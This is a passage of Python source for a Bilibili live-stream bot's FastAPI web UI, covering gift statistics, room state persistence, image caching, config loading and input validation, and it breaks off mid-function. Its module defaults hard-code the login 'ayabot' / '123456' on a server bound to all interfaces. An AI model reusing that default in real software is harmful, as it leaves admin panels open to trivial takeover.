"""
BiliRobot WebUI — 送礼统计 & 精美导出

Features:
- 登录认证（config.yaml 可配置账号密码）
- 送礼排行 (礼物/盲盒/全部)
- 精美导出：多列布局、时间显示、类型筛选
- 手动清理旧数据
- 礼物图标来自 bilibili-api 官方
"""

from __future__ import annotations

import asyncio
import copy
import datetime
import hashlib
import inspect
import ipaddress
import urllib.parse
import json
import logging
import os
import re
import secrets
import shutil
import sqlite3
import sys
import threading
import time
import uuid
from pathlib import Path
from typing import Any, Optional
from urllib.parse import unquote

import aiohttp
import yaml
from fastapi import FastAPI, Request, Response as FastResponse
from starlette.responses import FileResponse
from fastapi.responses import HTMLResponse, JSONResponse, Response
import uvicorn

from bilibili_api import live

from app import tzutil
from app.config import (ConfigError, DEFAULT_ROOMS_DIR, atomic_write_text, load_config,
                        norm_path, yaml_load_text)
from app.danmaku_xml import MAX_XML_BYTES as _MAX_XML_BYTES
from app.process_manager import start_room, stop_room, restart_room, room_status, clean_room, clean_room_async, set_rooms_base_dir, start_room_async, stop_room_async, restart_room_async, start_periodic_log_cleanup, register_periodic_task, cleanup_all_stale_pidfiles, last_exit_code
from app.redact import redact_text, redact_url
from app.version import get_version, get_version_display

_APP_VERSION = get_version_display()

logger = logging.getLogger("webui")

# 全局配置，由 init_app() 设置
AUTH_USER = "ayabot"
AUTH_PASS = "123456"
_SESSION_TIMEOUT = 3600
#: 「弹幕连接假死」的判定阈值（秒）：多久没收到任何事件就认为连接已经半开。
#: **必须与 `app/bot.py` 的 `_DANMAKU_SILENCE_TIMEOUT` 一致** —— 那边负责真的重连，
#: 这边只负责把同一件事显示给用户；两个数字不一样就会出现「守护说在重连、
#: 界面说一切正常」。`check_danmaku_liveness.py` 会对账这两个值。
_DANMAKU_SILENCE_HINT = 180
#: 「进程说在运行、但心跳已经停了」的判定阈值（秒）。心跳每 15 秒写一次，
#: 60 秒没有任何更新基本就说明机器人不工作了（被系统挂起、内嵌 Task 死了、
#: 或者 PID 文件指向了一个被复用的进程号）。
_HEARTBEAT_STALE = 60
#: 判断「这个事件名像不像礼物类」的关键词。必须和 `app/bot.py` 的
#: `_GIFT_LIKE_HINTS` 一致 —— 机器人靠它发现「B站 推了我不认识的礼物事件」，
#: 服务端靠它把那些事件从 `event_types` 里挑出来。两处不一致就会出现
#: 「机器人说有未知礼物事件、界面说没有」。
_GIFT_EVENT_HINTS = ("GIFT", "COMBO")


def _looks_like_gift_event(name: str) -> bool:
    """事件名像不像礼物类（大小写不敏感）。"""
    up = str(name or "").upper()
    return any(h in up for h in _GIFT_EVENT_HINTS)


_HTTP_HOST = "0.0.0.0"
_HTTP_PORT = int(os.environ.get("AYABOT_PORT", "19810"))
_DB_PATH = "data/bot.db"
# 房间库路径缓存：f"{rooms根目录}|{room_id}" → (config.yaml mtime, size, Path)
_ROOM_DB_PATH_CACHE: dict[str, tuple[float, int, Path]] = {}
#: 房间库路径缓存的条数上限。键是 (房间目录, config mtime, config size)，
#: 每次保存 config.yaml 都会产生新键 —— 不封顶的话常驻服务会一直涨。
_ROOM_DB_PATH_CACHE_MAX = 512

# LLM 配置（可变引用，webui 可保存更新）
_LLM_CONFIG_DICT: dict[str, Any] = {}
_CONFIG_YAML_PATH: str = "config.yaml"
# 房间状态持久化文件（记录哪些房间在重启前是启动的）
_ROOM_STATES_PATH: str = "data/room_states.json"
# 外部 API Token（用于 astrbot 插件等第三方查询）
_API_TOKEN: str = ""
# 外部 API 域名（留空则自动检测）
_API_DOMAIN: str = ""

# 图片代理缓存
_IMAGE_CACHE_DIR: str = "data/cache/images"
_IMAGE_CACHE_MAX_AGE = 86400 * 7  # 磁盘缓存保留 7 天
#: 缓存目录的**总大小**上限。只按天数清是不够的：一场热门直播能缓存上千张
#: 头像/礼物图标，全都在 7 天之内，目录照样涨到几个 GB。
_IMAGE_CACHE_MAX_BYTES = 200 * 1024 * 1024
_PROXY_SEMAPHORE = asyncio.Semaphore(3)  # 最多 3 个并发请求
_PROXY_IN_FLIGHT: dict[str, asyncio.Future] = {}  # 正在进行的请求去重


def _get_image_cache_path(url: str) -> Path:
    """根据 URL 生成缓存文件路径（以 URL 的 MD5 命名）。"""
    md5 = hashlib.md5(url.encode()).hexdigest()
    ext = Path(url.split("?")[0]).suffix or ".jpg"
    return Path(_IMAGE_CACHE_DIR) / f"{md5}{ext}"


def _clean_expired_cache() -> None:
    """清理过期缓存文件，并把目录总量压回上限以内。

    两件事都要做：
      - 按天数清（7 天没被访问过的图不会再被请求）；
      - **按总量清**：一场热门直播能缓存上千张头像/礼物图标，全都在 7 天之内，
        只按天数清目录照样涨到几个 GB。超限时按「最久没被写过」的顺序删到
        上限的 80%，留出余量免得每个小时都触发一次。
    """
    try:
        cache_dir = Path(_IMAGE_CACHE_DIR)
        if not cache_dir.exists():
            return
        now = time.time()
        files: list[tuple[float, int, Path]] = []
        for f in cache_dir.iterdir():
            try:
                if not f.is_file():
                    continue
                st = f.stat()
            except OSError:
                continue
            if now - st.st_mtime > _IMAGE_CACHE_MAX_AGE:
                f.unlink(missing_ok=True)
                continue
            files.append((st.st_mtime, st.st_size, f))

        total = sum(size for _m, size, _f in files)
        if total <= _IMAGE_CACHE_MAX_BYTES:
            return
        target = int(_IMAGE_CACHE_MAX_BYTES * 0.8)
        files.sort(key=lambda x: x[0])       # 最久没写的先删
        for _mtime, size, f in files:
            if total <= target:
                break
            try:
                f.unlink(missing_ok=True)
                total -= size
            except OSError:
                pass
        logger.info("image cache trimmed to %.1f MB", total / 1048576)
    except Exception:  # noqa: BLE001
        pass


def _save_image_cache(url: str, data: bytes) -> None:
    """保存图片到磁盘缓存。"""
    try:
        path = _get_image_cache_path(url)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
    except Exception:
        pass


def _load_image_cache(url: str) -> Optional[bytes]:
    """从磁盘缓存读取图片，过期则删除并返回 None。"""
    try:
        path = _get_image_cache_path(url)
        if path.exists():
            age = time.time() - path.stat().st_mtime
            if age < _IMAGE_CACHE_MAX_AGE:
                return path.read_bytes()
            else:
                path.unlink(missing_ok=True)
    except Exception:
        pass
    return None


def _save_room_states() -> None:
    """保存当前各房间的运行状态到文件。"""
    try:
        rooms = _list_rooms_from_disk()
        states = {}
        for r in rooms:
            rid = r["room_id"]
            states[rid] = room_status(rid) == "running"
        _base().joinpath(_ROOM_STATES_PATH).parent.mkdir(parents=True, exist_ok=True)
        atomic_write_text(_base().joinpath(_ROOM_STATES_PATH),
                          json.dumps(states, ensure_ascii=False))
    except Exception as exc:
        logger.warning("save room states failed: %s", exc)


def _load_room_states() -> dict[str, bool]:
    """读取之前保存的房间状态。**只返回 dict。**

    以前是 `return json.loads(...)`：文件里若是列表/字符串/null（手改、旧版本、
    写了一半被外部程序补全），这个函数就把它们原样返回给调用方。后果是**永久性**的：

      `_load_desired_states()` 的「首次升级迁移」分支拿到列表 →
      `_save_desired_states(list)` 把 **列表** 写进 desired_states.json（`json.dumps`
      对列表同样成功）→ 之后每次启动读到的都是列表 → `desired.get(...)` /
      `states[room_id] = ...` 抛 `TypeError: list indices must be integers`。

    实测：`room_states.json` 是 `["1946287911"]` 时，`_mark_desired()` 抛 TypeError，
    而 `api_start_room` 里它是在 `await start_room_async()` **之后**调的 ——
    机器人已经起来了、接口却回 500「启动失败」，用户再点一次就多一个 Bot。
    """
    try:
        p = _base() / _ROOM_STATES_PATH
        if p.exists():
            data = json.loads(p.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return {str(k): bool(v) for k, v in data.items()}
            logger.warning(
                "room_states.json 顶层不是对象（%s），已忽略；"
                "为避免把畸形内容迁移成 desired_states，本次不写盘。",
                type(data).__name__)
    except Exception as exc:
        logger.warning("load room states failed: %s", exc)
    return {}


# ── 期望状态（用户显式 start/stop 决定，守护进程据此自动恢复） ──

_DESIRED_STATES_PATH = "data/desired_states.json"


def _desired_path() -> Path:
    return _base() / _DESIRED_STATES_PATH


def _load_desired_states() -> dict[str, bool]:
    p = _desired_path()
    if p.exists():
        try:
            data = json.loads(p.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return {str(k): bool(v) for k, v in data.items()}
        except Exception as exc:
            logger.warning("load desired states failed: %s", exc)
    # 首次升级：从旧 room_states.json 迁移
    legacy = _load_room_states()
    if legacy:
        _save_desired_states(legacy)
        return legacy
    # 再退一步：托盘版会写 running_rooms.json（退出时快照），也当成期望运行
    tray_snapshot = _load_tray_running_rooms()
    if tray_snapshot:
        states = {rid: True for rid in tray_snapshot}
        _save_desired_states(states)
        logger.info("desired states 由 running_rooms.json 迁移: %s", list(states))
        return states
    # 最后一层：从各房间的心跳 phase 推断（崩溃/直接关电脑的用户没有上面两个文件）
    boot = _bootstrap_desired_from_heartbeats()
    if boot:
        _save_desired_states(boot)
        logger.info("desired states 由心跳推断: %s", boot)
        return boot
    return {}


#: 心跳里哪些 `phase` 表示「用户期望这个房间在跑」。
#: `waiting_login` 是「机器人在跑、只是等扫码」（`AuthManager._write_waiting_heartbeat`），
#: 不把它算进来，凭证过期的用户关掉软件再打开就再也起不来了。
_DESIRED_PHASES = ("running", "waiting_login")


def _bootstrap_desired_from_heartbeats() -> dict[str, bool]:
    """首次升级/首次运行：按心跳文件里的 phase 推断房间是否本来就该在跑。

    只认 `phase in ("running", "waiting_login")` 的（用户之前确实开着）。
    停过的房间心跳里是 stopped，不写进期望状态，避免升级后把用户主动停掉的房间拉起来。

    **`waiting_login` 必须算「该跑」**：那是机器人正常在跑、只是凭证失效了在等扫码
    （`AuthManager._write_waiting_heartbeat()` 写的）。以前只认 `running`，于是：

        凭证过期 → 界面红条「请重新扫码」→ 用户先关掉软件去扫码/找密码
        → 再打开 → desired 里没有这个房间 → **房间根本不启动**
        → 用户看到的就是「机器人又自己关了」，而且这次连红条都没有

    这条和「扫码后凭据不生效」叠在一起，正好是用户报的「打开时凭证失效」
    与「机器人意外关闭」两件事连成一条链。
    """
    states: dict[str, bool] = {}
    try:
        from app.config import DEFAULT_ROOMS_DIR  # noqa: PLC0415

        base = _base() / DEFAULT_ROOMS_DIR
        if not base.exists():
            return {}
        for d in sorted(base.iterdir()):
            # 走 _room_data_file：自定义 sqlite_path 的房间心跳不在 data/ 下
            hb = _room_data_file(d.name, "bot_status.json")
            if not hb.exists():
                continue
            try:
                data = json.loads(hb.read_text(encoding="utf-8"))
            except Exception:  # noqa: BLE001
                continue
            if isinstance(data, dict) and data.get("phase") in _DESIRED_PHASES:
                states[d.name] = True
    except Exception as exc:  # noqa: BLE001
        logger.debug("bootstrap desired states failed: %s", exc)
    return states


def _load_tray_running_rooms() -> list[str]:
    """读取旧托盘版退出时写的 running_rooms.json（升级迁移用）。"""
    try:
        p = _base() / "running_rooms.json"
        if p.exists():
            data = json.loads(p.read_text(encoding="utf-8"))
            if isinstance(data, list):
                return [str(x) for x in data if str(x).strip()]
    except Exception as exc:  # noqa: BLE001
        logger.debug("load running_rooms.json failed: %s", exc)
    return []


def _save_desired_states(states: dict[str, bool]) -> bool:
    """写「期望状态」。返回是否真的落盘。

    **返回值必须往上传**：这个文件决定「下次启动要不要把机器人拉起来」。
    写失败时以前只记一条 warning，接口照样回 `{"ok": true}` —— 用户点「启动」
    看到机器人跑起来了，关掉软件再打开，房间却是停的（`desired` 里没有它，
    `room_states.json` 也可能因为同一个原因写失败）→ 用户的原话就是
    「机器人有时候会意外关闭，点一下重启又好了」。
    """
    try:
        p = _desired_path()
        p.parent.mkdir(parents=True, exist_ok=True)
        # 原子写：这个文件决定「重启后要不要把机器人拉起来」，
        # 截断成半截 JSON 会让所有房间的期望状态丢掉（用户看到「机器人没自动恢复」）。
        atomic_write_text(p, json.dumps(states, ensure_ascii=False))
        return True
    except Exception as exc:
        logger.warning("save desired states failed: %s", exc)
        return False


def _mark_desired(room_id: str, running: bool) -> bool:
    """记下用户对某个房间的期望状态，返回是否成功落盘。

    **绝不能抛异常**：调用它的时候机器人往往已经启动成功了（`api_start_room`
    里就在 `await start_room_async()` 之后），这里一抛就变成「机器人在跑、
    接口回 500 启动失败」，用户再点一次就多一个 Bot。

    「返回的一定是 dict」这个不变量由 `_load_room_states` / `_load_desired_states`
    各自保证（它们都不许把畸形 JSON 原样返回），所以这里不再重复判形状 ——
    重复的兜底没有任何测试能反证它，只会掩盖上游的回归。
    """
    try:
        states = _load_desired_states()
        states[str(room_id)] = bool(running)
        return _save_desired_states(states)
    except Exception as exc:  # noqa: BLE001
        logger.warning("mark desired failed: room=%s running=%s err=%s",
                       room_id, running, exc)
        return False


def _persist_warning(room_id: str, ok: bool, what: str, stopping: bool = False) -> str:
    """期望状态没写进磁盘时给前端的提示（空串 = 一切正常）。

    **停止和启动的后果是相反的**，不能共用一句话：启动没记住 → 下次不会自动跑；
    停止没记住 → 下次（守护/重启后）**还会自己跑起来**，用户看到的就是
    「点了停止，过一会儿又开始发弹幕了」。
    """
    if ok:
        return ""
    if stopping:
        return (f"机器人已{what}，但「停止」没能记到磁盘"
                f"（{_desired_path()} 写入失败）。守护进程或软件重启后，"
                f"这个房间可能**又自己跑起来**；如果它又发弹幕了，请再点一次停止。"
                f"常见原因：磁盘已满 / 数据目录只读。")
    return (f"机器人已{what}，但「下次启动自动恢复」的开关没能保存"
            f"（{_desired_path()} 写入失败）。重启软件后这个房间可能不会自动运行，"
            f"常见原因：磁盘已满 / 数据目录只读。")


def _room_exists(room_id: str) -> bool:
    """房间目录 + config.yaml 是否都存在。

    启停类接口必须先区分「房间不存在」和「房间存在但启动失败」：
    以前 `/start` 对不存在的房间一律 500「启动失败，请检查配置」，
    用户界面上如果还留着一个已删除房间的按钮，点下去看到的是
    「请检查配置」—— 而那个房间的配置根本不存在，怎么检查都没用。
    """
    try:
        from app.config import get_room_path

        return (get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml").exists()
    except Exception:  # noqa: BLE001
        return False


def _room_data_file(room_id: str, name: str) -> Path:
    """房间状态文件（心跳/凭证状态/崩溃记录）路径 —— **唯一口径**。

    必须和 Bot 侧一致：`app/auth.py`、`app/bot.py`、`app/process_manager.py`
    全都写在 `Path(config.storage.sqlite_path).parent` 下。
    这里以前写死 `<rooms>/<rid>/data/`，于是配置过自定义 `sqlite_path` 的房间：
      - 机器人往 A 目录写心跳，WebUI 去 B 目录读 → 永远读不到
      - 守护进程判定「running 但从没写过心跳」→ 判僵尸 → 无限重启
      - `auth_status.json` 同样读不到 → 凭证失效时不提示重新登录
    默认配置下两者恰好都是 `<room>/data`，所以这个 bug 只在改过 sqlite_path
    的房间上发作，但发作时表现正是「机器人莫名其妙一直重启」。
    """
    try:
        return _room_db_path(room_id).parent / name
    except Exception:  # noqa: BLE001 - 配置坏掉时退回默认目录
        return _base() / "rooms" / room_id / "data" / name


def _json_safe(value, _depth: int = 0):
    """把 JSON 值里的**非有限浮点**（`Infinity` / `-Infinity` / `NaN`）换成 0。

    为什么必须在**读**的时候就修：Starlette 的 `JSONResponse` 用
    `json.dumps(..., allow_nan=False)` 序列化，响应里只要有一个
    `Infinity`/`NaN` 就抛
    `ValueError: Out of range float values are not JSON compliant` → 整个接口 500。
    而 `json.loads` **接受** 这三个字面量（JSON 扩展），所以一份被手改过、
    被旧版本写过、或半截写入后被补全的心跳文件，就能把 `/api/rooms`
    打成 500 —— 用户看到的是「后台打不开」。

    实测（真 uvicorn）：`bot_status.json` 写成 `{"ts": 1, "phase": Infinity}`
    时 `/api/rooms` 直接 500，哪怕 `phase` 只是用来做字符串比较。

    `_depth` 只是防御环状结构（JSON 里不会有，但 dict 可能被外部塞进来）。
    """
    if _depth > 8:
        return value
    if isinstance(value, float):
        # `value != value` 是 NaN 的判定；`isinf` 处理正负无穷
        if value != value or value in (float("inf"), float("-inf")):
            return 0
        return value
    if isinstance(value, dict):
        return {k: _json_safe(v, _depth + 1) for k, v in value.items()}
    if isinstance(value, (list, tuple)):
        return [_json_safe(v, _depth + 1) for v in value]
    return value


def _read_room_json(room_id: str, name: str) -> dict:
    """读房间状态文件；主路径不存在时退回默认的 `rooms/<id>/data/`。

    兜底是必要的：配置解析失败时（比如 `anchor_uid` 写成字母），
    机器人会把原因写到 `rooms/<id>/data/bot_error.json`，
    但 `_room_data_file()` 走的是「配置文件里的 sqlite_path 目录」——
    配置本身半好半坏时两者可能不是同一个目录，用户就看不到原因了。

    返回值统一过 `_json_safe`：这几个文件是**磁盘上的 JSON**，被手改、
    被旧版本写过、被外部工具补全都很正常，里面的 `Infinity`/`NaN`
    会让接口在序列化响应时 500（见 `_json_safe` 的说明）。
    """
    for path in (_room_data_file(room_id, name),
                 _base() / "rooms" / room_id / "data" / name):
        try:
            if path.exists():
                data = json.loads(path.read_text(encoding="utf-8"))
                if isinstance(data, dict):
                    return _json_safe(data)
        except Exception:  # noqa: BLE001
            continue
    return {}



def get_llm_config() -> dict[str, Any]:
    """公开访问 LLM 配置（bot 通过此函数获取运行时配置）."""
    return _LLM_CONFIG_DICT


def init_app(config: Any = None, config_path: str = "config.yaml") -> None:
    """从 AppConfig 初始化 WebUI 配置.
    
    Args:
        config: AppConfig 对象
        config_path: 配置文件的实际路径（用于解析相对路径）
    """
    global AUTH_USER, AUTH_PASS, _SESSION_TIMEOUT, _HTTP_HOST, _HTTP_PORT, _DB_PATH, _LLM_CONFIG_DICT, _CONFIG_YAML_PATH, _ROOMS_BASE_DIR, _API_TOKEN, _API_DOMAIN
    if config is None:
        _fallback_read_config()
        return
    # 全局时区唯一来源：所有「今天/某月/按日期筛选」都用它
    tzutil.set_config_timezone(getattr(getattr(config, "runtime", None), "timezone", "") or "Asia/Shanghai")
    AUTH_USER = config.web_ui.username
    AUTH_PASS = config.web_ui.password
    _SESSION_TIMEOUT = config.web_ui.session_timeout
    _HTTP_HOST = config.web_ui.host
    _HTTP_PORT = config.web_ui.port
    _DB_PATH = config.storage.sqlite_path
    if not os.path.isabs(_DB_PATH):
        _DB_PATH = str(Path(config_path).parent / _DB_PATH)
    _API_TOKEN = config.web_ui.api_token
    _API_DOMAIN = config.web_ui.api_domain
    _LLM_CONFIG_DICT.update({
        "enabled": config.llm.enabled,
        "provider": config.llm.provider,
        "api_key": config.llm.api_key,
        "base_url": config.llm.base_url,
        "model": config.llm.model,
        "wake_word": config.llm.wake_word,
        "temperature": config.llm.temperature,
        "top_p": config.llm.top_p,
        "max_tokens": config.llm.max_tokens,
        "system_prompt": config.llm.system_prompt,
        "context": {
            "enabled": config.llm.context.enabled,
            "mode": config.llm.context.mode,
            "content": config.llm.context.content,
            "max_messages": config.llm.context.max_messages,
        },
    })
    _CONFIG_YAML_PATH = config_path
    # 房间管理的基础目录 = 项目根目录（rooms/ 所在位置）
    # 当 config 在 rooms/<id>/config.yaml 时，往上两级到项目根
    cfg_parent = Path(_CONFIG_YAML_PATH).parent if _CONFIG_YAML_PATH else Path.cwd()
    if cfg_parent.parent.name == DEFAULT_ROOMS_DIR:
        _ROOMS_BASE_DIR = str(cfg_parent.parent.parent.resolve())
    else:
        _ROOMS_BASE_DIR = str(cfg_parent.resolve())
    set_rooms_base_dir(_ROOMS_BASE_DIR)
    logger.info("webui configured: host=%s port=%s db=%s", _HTTP_HOST, _HTTP_PORT, os.path.abspath(_DB_PATH))

    # 初始化/同步 users.json（不覆盖已通过 WebUI 修改过密码的账号）
    _init_users()

    # 初始化图片代理缓存目录
    global _IMAGE_CACHE_DIR
    _IMAGE_CACHE_DIR = str(_base() / "data/cache/images")
    Path(_IMAGE_CACHE_DIR).mkdir(parents=True, exist_ok=True)
    _clean_expired_cache()
    logger.info("image proxy cache dir: %s", _IMAGE_CACHE_DIR)


def _fallback_read_config() -> None:
    global _DB_PATH, AUTH_USER, AUTH_PASS, _CONFIG_YAML_PATH, _LLM_CONFIG_DICT, _ROOMS_BASE_DIR, _API_TOKEN, _API_DOMAIN
    _cfg_path = Path("config.yaml")
    if _cfg_path.exists():
        _raw = yaml_load_text(_cfg_path.read_text(encoding='utf-8')) or {}
        _DB_PATH = str(_raw.get("storage", {}).get("sqlite_path", "data/bot.db"))
        if not os.path.isabs(_DB_PATH):
            _DB_PATH = str(_cfg_path.parent / _DB_PATH)
        web_ui = _cfg_dict(_raw.get("web_ui"))
        if web_ui.get("username"):
            AUTH_USER = web_ui["username"]
        if web_ui.get("password"):
            AUTH_PASS = web_ui["password"]
        _API_TOKEN = str(web_ui.get("api_token", ""))
        _API_DOMAIN = str(web_ui.get("api_domain", ""))
        # 走 fallback 启动（没有现成 AppConfig）时也要把全局时区定下来
        tzutil.set_config_timezone(
            (_raw.get("runtime", {}) or {}).get("timezone") or "Asia/Shanghai")
    _CONFIG_YAML_PATH = str(_cfg_path.resolve())
    _ROOMS_BASE_DIR = str(Path(_CONFIG_YAML_PATH).parent.resolve())
    set_rooms_base_dir(_ROOMS_BASE_DIR)
    # 加载 LLM 配置到内存
    llm_raw = _raw.get("llm", {}) if _cfg_path.exists() else {}
    _LLM_CONFIG_DICT.update({
        "enabled": llm_raw.get("enabled", False),
        "provider": llm_raw.get("provider", "openai"),
        "api_key": llm_raw.get("api_key", ""),
        "base_url": llm_raw.get("base_url", ""),
        "model": llm_raw.get("model", ""),
        "wake_word": llm_raw.get("wake_word", "ayabot"),
        "temperature": llm_raw.get("temperature", 0.7),
        "top_p": llm_raw.get("top_p", 0.9),
        "max_tokens": llm_raw.get("max_tokens", 150),
        "system_prompt": llm_raw.get("system_prompt", ""),
        "context": {
            "enabled": llm_raw.get("context", {}).get("enabled", True),
            "mode": llm_raw.get("context", {}).get("mode", "isolated"),
            "content": llm_raw.get("context", {}).get("content", "llm_only"),
            "max_messages": llm_raw.get("context", {}).get("max_messages", 10),
        },
    })
    logger.info("webui using db (fallback): %s", os.path.abspath(_DB_PATH))

    # 初始化/同步 users.json（不覆盖已修改过的密码）
    _init_users()


app = FastAPI(title="BiliRobot Manager")


#: 数据目录写不进时的统一说明。**这是真实用户会遇到的事**：
#: 把 exe 放在 `C:\Program Files\...` 或某个受保护目录，平时一切正常，
#: 直到他改密码 / 删账号 / 保存模板 —— 那时后端抛 PermissionError，
#: FastAPI 默认回一句 `Internal Server Error`，用户完全不知道发生了什么，
#: 只会说「点了没反应 / 报错了」。
def _disk_error_hint(exc: BaseException) -> str:
    """把「写盘失败」翻译成用户能照着做的话。"""
    errno = getattr(exc, "errno", None)
    if isinstance(exc, PermissionError) or errno in (13, 5):
        return ("数据目录**不可写**。最常见的原因：程序放在 Program Files 这类"
                "受保护目录、文件被杀毒/安全软件锁住、或目录权限被改过。"
                "请把 Ayabot 整个目录移到你确定能写的路径（例如 D:\\Ayabot，"
                "或桌面上新建的文件夹），再重新打开；实在要装在原处，"
                "就右键 exe「以管理员身份运行」。")
    if errno == 28:
        return ("磁盘**已满**，写不进去。请清理磁盘（尤其是程序所在的分区）后重试；"
                "房间数据在 程序目录\\rooms\\<房间号>\\data\\bot.db。")
    if isinstance(exc, OSError):
        return (f"写入失败（{exc}）。如果反复出现，请检查磁盘空间、"
                f"目录权限，以及是否有安全软件正在锁文件。")
    return f"写入失败：{exc}"


@app.exception_handler(PermissionError)
async def _handle_permission_error(request: Request, exc: PermissionError):
    """任何接口里漏网的 PermissionError 都要说清「为什么、怎么办」。

    各接口自己 catch 的是**预期内**的错误；这一层兜的是「程序装在只读目录」
    这种**装完才发现**的环境问题 —— 它可能发生在任何一个写盘的地方
    （users.json / 模板 / 房间配置 / 凭据 / 日志）。
    """
    logger.error("写盘被拒绝：%s %s -> %s", request.method, request.url.path, exc)
    return JSONResponse(
        {"error": f"保存失败：{_disk_error_hint(exc)}", "hint": "disk_not_writable"},
        status_code=500)


@app.exception_handler(OSError)
async def _handle_os_error(request: Request, exc: OSError):
    """磁盘满 / 句柄耗尽 / 路径过长 之类的系统级写入失败。"""
    logger.error("系统级写盘失败：%s %s -> %s", request.method, request.url.path, exc)
    return JSONResponse(
        {"error": _disk_error_hint(exc), "hint": "os_error"}, status_code=500)


def _db_error_hint(exc: BaseException) -> str:
    """把 `sqlite3.DatabaseError` 翻译成用户能照着做的话。

    真实场景：断电、磁盘写满、把 bot.db 从别处拷了一半过来、杀毒软件隔离了
    部分扇区 —— 库文件就坏了。这时大部分统计接口都有自己的 `except` 会回
    中文，但**漏一个就是纯英文 `Internal Server Error`**（实测 `stats_check`
    和 `imports` 就是这样），用户只会说「统计坏了 / 报错了」。
    """
    text = str(exc)
    low = text.lower()
    if "no such table" in low:
        return ("这个房间还没有统计表（通常是刚建的房间，还没有收到过礼物）。"
                "如果直播间明明有人送礼，说明机器人没有写进这个库。")
    if "not a database" in low or "malformed" in low or "encrypted" in low:
        return (f"数据库文件**损坏了**（{text}）。可能原因：断电、磁盘写满、"
                "拷贝过程中断、杀毒软件隔离。"
                "房间数据在 程序目录\\rooms\\<房间号>\\data\\bot.db —— "
                "可以先把它改名备份（例如 bot.db.bad），重启后机器人会新建一个空库并从此刻"
                "重新统计（历史数据不会自动恢复）。")
    if "locked" in low or "busy" in low:
        return (f"数据库正被占用（{text}）。常见原因：另一个 Ayabot 实例 / 数据库"
                "查看工具正在读写同一个 bot.db。请关掉其它实例后重试。")
    return f"读取统计数据库失败（{text}）"


@app.exception_handler(sqlite3.DatabaseError)
async def _handle_db_error(request: Request, exc: sqlite3.DatabaseError):
    """兜住所有漏网的数据库错误（`sqlite3.OperationalError` 也是它的子类）。"""
    logger.error("数据库错误：%s %s -> %s", request.method, request.url.path, exc)
    return JSONResponse(
        {"error": _db_error_hint(exc), "hint": "db_error"}, status_code=500)


@app.exception_handler(tzutil.BadDateError)
async def _handle_bad_date(request: Request, exc: tzutil.BadDateError):
    """日期参数不合法 → 400（不是 500）。

    这些接口全都接收 `YYYY-MM-DD` 字符串，而字符串来自 URL —— 用户手改、
    书签里留着旧值、日期控件给出很远的年份，都能送进非法值。以前只有
    `ranking` 自己 catch 了 ValueError，其余一律 500 + 一句英文：
    `time data 'abc' does not match format '%Y-%m-%d'` /
    `date value out of range`（后者来自 `9999-12-31` 加 1 天溢出）。

    在**一处**兜住，以后新加的日期接口就不用再记着写 except。
    """
    logger.info("日期参数不合法：%s %s -> %s", request.method, request.url.path, exc)
    return JSONResponse(
        {"error": str(exc), "hint": "bad_date"}, status_code=400)


async def _json_object(request: Request) -> tuple[dict, JSONResponse | None]:
    """读请求体并要求**顶层是 JSON 对象**。返回 `(body, 错误响应)`。

    `try: body = await request.json() except: return 400` 只挡住了「解析失败」，
    挡不住「解析成功但不是对象」—— `json.loads("[1,2,3]")` / `"hello"` / `null` /
    `123` 都成功，然后 `body.get(...)` 抛 `AttributeError: 'list' object has no
    attribute 'get'`，**在 try 之外** → 500 Internal Server Error。

    实测（写接口模糊测试，38 个写接口 × 21 种请求体）：**17 个接口**
    （`/api/templates`、`/api/admin/users`、`/api/bili_accounts*`、`/api/rooms`、
    `/api/general_config`、`/api/llm_config*`、`/api/user/password`、
    `/api/users/*`、`/api/delete_old`、`/api/external/api_domain` …）
    在请求体是数组/字符串/null/数字时全部回 500。

    还有一个更隐蔽的：**深度嵌套**的 JSON 让 `json.loads` 抛 `RecursionError`。
    它虽然是 `RuntimeError` 子类、能被 `except Exception` 接住变 400，
    但解析发生在 `body.get` 之前还是之后决定了它是 400 还是 500 ——
    统一走这里之后一律 400。

    错误响应带 `ok: False`：有些端点的前端只看 `data.ok`，
    只回 `{"error": ...}` 会被当成成功（历史 bug，见 `/api/rooms/{id}/config`）。
    """
    try:
        body = await request.json()
    except RecursionError:
        return {}, JSONResponse(
            {"ok": False, "error": "请求体嵌套太深，无法解析"}, status_code=400)
    except Exception:  # noqa: BLE001
        return {}, JSONResponse(
            {"ok": False, "error": "请求体不是合法的 JSON"}, status_code=400)
    if not isinstance(body, dict):
        return {}, JSONResponse(
            {"ok": False,
             "error": f"请求体必须是 JSON 对象（收到 {type(body).__name__}）"},
            status_code=400)
    return body, None


def _sfield(body: dict, key: str, default: str = "") -> str:
    """取**字符串**字段：不是字符串就退回默认值，绝不让调用方 `.strip()` 抛异常。

    实测（写接口模糊测试）：`{"username": ["x"]}` / `null` / `true` 打到
    `POST /api/users/update`、`POST /api/admin/users` 上都是
    `AttributeError: 'list' object has no attribute 'strip'` → 500。
    数字当字符串是安全的（`str(123)`），布尔不当（`true` 不是用户名）。
    """
    v = body.get(key, default)
    if isinstance(v, str):
        return v
    if isinstance(v, bool):
        return default
    if isinstance(v, (int, float)):
        return str(v)
    return default


def _listfield(body: dict, key: str) -> list[str]:
    """取**列表**字段（房间号列表）：接受数组，也接受逗号/空格分隔的字符串。

    以前直接把 `body.get("allowed_rooms")` 存进 users.json ——
    传个 dict 进去，`set(allowed or [])` 会拿它的**键**当房间号；
    传个字符串进去，`set("1946287911")` 会把每个字符都当成一个房间号
    （授权一个都不生效，还多出 7 个不存在的房间）。

    只接受数组又走到另一个极端：手写接口/老版本前端传
    `"allowed_rooms": "1946287911,1946287912"` 会被**静默**当成「没有任何房间」，
    用户保存完看到「授权房间：无」，只能怀疑保存功能坏了。字符串按分隔符拆开。
    """
    v = body.get(key)
    if v is None:
        return []
    if isinstance(v, str):
        parts = re.split(r"[,;，；\s]+", v.strip())
        return [p for p in parts if p]
    if not isinstance(v, (list, tuple, set)):
        # dict / bool / 数字：意图不明，宁可不授权也不要授权错房间，
        # 但要留一条日志 —— 静默清空权限是最难查的一类「保存了没效果」。
        logger.warning("%s 的类型是 %s，按「不授权任何房间」处理（收到 %r）",
                       key, type(v).__name__, v)
        return []
    out: list[str] = []
    for x in v:
        if isinstance(x, bool):
            continue
        if isinstance(x, (str, int)):
            text = str(x).strip()
            if text:
                out.append(text)
    return out


def _error_response(exc: BaseException, prefix: str = "") -> JSONResponse:
    """把端点 `except` 里的异常翻译成 (状态码, 文案)。

